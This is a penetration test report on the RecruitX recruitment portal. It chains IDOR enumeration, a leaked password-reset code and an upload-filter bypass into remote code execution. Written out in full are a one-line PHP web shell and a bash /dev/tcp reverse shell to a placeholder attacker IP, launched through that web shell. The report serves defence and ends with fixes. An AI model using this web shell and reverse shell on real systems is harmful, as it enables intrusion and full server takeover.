# penetration-test-report-for-RecruitX-application

# RecruitX web application: penetration test report

**Target:** RecruitX Recruitment Portal
**Scope:** External Black-Box Web Application Assessment
**Date:** November 2026
**Classification:** Confidential

---

## 1. Executive summary

I performed a black-box penetration test of the RecruitX web application externally, without any insider information or credentials.

The goal was to find vulnerabilities, assess their business impact, and demonstrate how an attacker can compromise the web application and the underlying server.

I achieved remote code execution (RCE) on the target server. This was not the result of a single major flaw but a chain of four different vulnerabilities:

1. Insecure Direct Object Reference (IDOR): Allowed enumeration of all user records and identification of the administrator account.
2. Broken Password Reset Mechanism: Disclosed reset tokens in the HTTP response, leading to a full account takeover.
3. Insecure File Upload: Bypassed client-side and server-side filters to upload a malicious server-side script.
4. Web Shell Execution: Leveraged the uploaded script to execute arbitrary system commands and establish a reverse shell as the `www-data` user.

---

## 2. Methodology and techniques

I used a standard penetration testing methodology: Reconnaissance, Enumeration, Exploitation, Post-Exploitation.

- Reconnaissance and enumeration: nmap, gobuster.
- Web application assessment: Browser developer tools, curl.
- Exploitation: Manual payload crafting, netcat.

### Phase 1: Reconnaissance and enumeration

Port scanning:
```bash
nmap -sV -sC -p- <TARGET_IP>
```

Results:

Port 22: OpenSSH
Port 80: Apache httpd (PHP)
Port 3306: MySQL (Exposed to the Internet. Finding: Database must not be publicly accessible)
Port 8080: Alternative HTTP (Apache)

Directory enumeration:
```
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

Endpoints found: /admin/, /api/, /reset.php, /uploads/

### Phase 2: IDOR user enumeration
Type of vulnerability: CWE-639: Authorization Bypass

Severity: Medium

The /api/user API is not properly secured with authorization controls and has IDOR issues.
```
curl -s "http://<TARGET_IP>/api/user?id=1"
```

The API returns JSON output for id=1, which is the Administrator's ID. Traversing IDs from lower to higher values gives the full list of users in the system, including email addresses and roles.

Outcome: Found the Administrator account and high-value targets.

### Phase 3: Account hijack through exploitable password reset
Weakness: CWE-640: Weak Password Recovery and CWE-200: Information Disclosure

Priority: High

The /reset.php URL sends back the 6-digit reset code directly through the HTTP reply rather than by email.

Process for exploitation:

Send the email of the administrator to /reset.php.

Get the code from the HTTP reply.

Set a new password with this code.

Result: Full takeover of the top-level application user account.

### Phase 4: Bypassing file upload filters to achieve RCE
Vulnerability: CWE-434: Unrestricted upload of file with dangerous type

Severity: High

/admin/upload.php contains two bypassable filters. A client-side "accept" filter which can be bypassed using Dev Tools or Burp Suite, and a server-side blacklist that rejects files with the ".php" extension but allows .phtml.

Steps for exploit:

Create a webshell called shell.phtml:
```
<?php echo shell_exec($_GET['cmd']); ?>
```

Upload the file using the admin panel. Run commands in the system through the uploaded file:

```
curl "http://<TARGET_IP>/uploads/documents/shell.phtml?cmd=id"
```
Result: Arbitrary execution of commands in the backend server.

### Phase 5: Upgrading web shell access to interactive reverse shell
Vulnerability: CWE-94: Improper Control of Generation of Code (Post-exploitation)

Severity: Critical

With the command execution through the web shell, I managed to elevate access to an interactive reverse shell.

Exploitation process:

Setup a Netcat listener on the attacker machine:

```
nc -lvnp 444
```

Initiate the reverse shell payload by using the web shell link:

```
curl "http://<TARGET_IP>/uploads/documents/shell.phtml?cmd=bash%20-c%20'bash%20-i%20>%26%20/dev/tcp/<ATTACKER_IP>/4444%200>%261'"
```

Result: Interactive reverse shell was achieved with user www-data on the host recruitx-prod, resulting in complete compromise of the host.

Impact: Total control of the web server that enables an attacker to read any file, pivot into the internal network, or run ransomware.

## 3. Key findings
Client-side controls do not contribute to security at all. The accept attribute was easily bypassed within seconds. Server-side validation is absolutely required.

Blocklisting never works. The decision to block .php but allow .phtml is an example of bad architecture. Always use allowlisting.

Chaining vulnerabilities is important. None of the bugs were individually critical. But together, they led to total server compromise. This is how real-world attacks happen.

Opaque IDs are inherently resistant to IDOR. The use of UUIDs instead of sequential IDs makes enumeration impossible even if authorization is skipped.

##4. Recommendations and fixes
IDOR: Apply Role-based Access Control for all requests. Remove sequential numbering scheme for IDs, use UUIDs to ensure non-enumerability.

Password Reset: Do not send any reset tokens back in HTTP response. Use strong cryptographic tokens (more than 32 chars), short TTL (15 mins), and implement rate limiting.

File Upload: Adopt strict allowlist on server side for allowed file types and MIME types. Rename uploaded files, and store them outside the web root (or in cloud storage with no exec access).

RCE and Reverse Shell: Remove vulnerable PHP functions (shell_exec, exec, system) from the php.ini configuration file. Adopt egress firewall rules to prevent outbound communication.
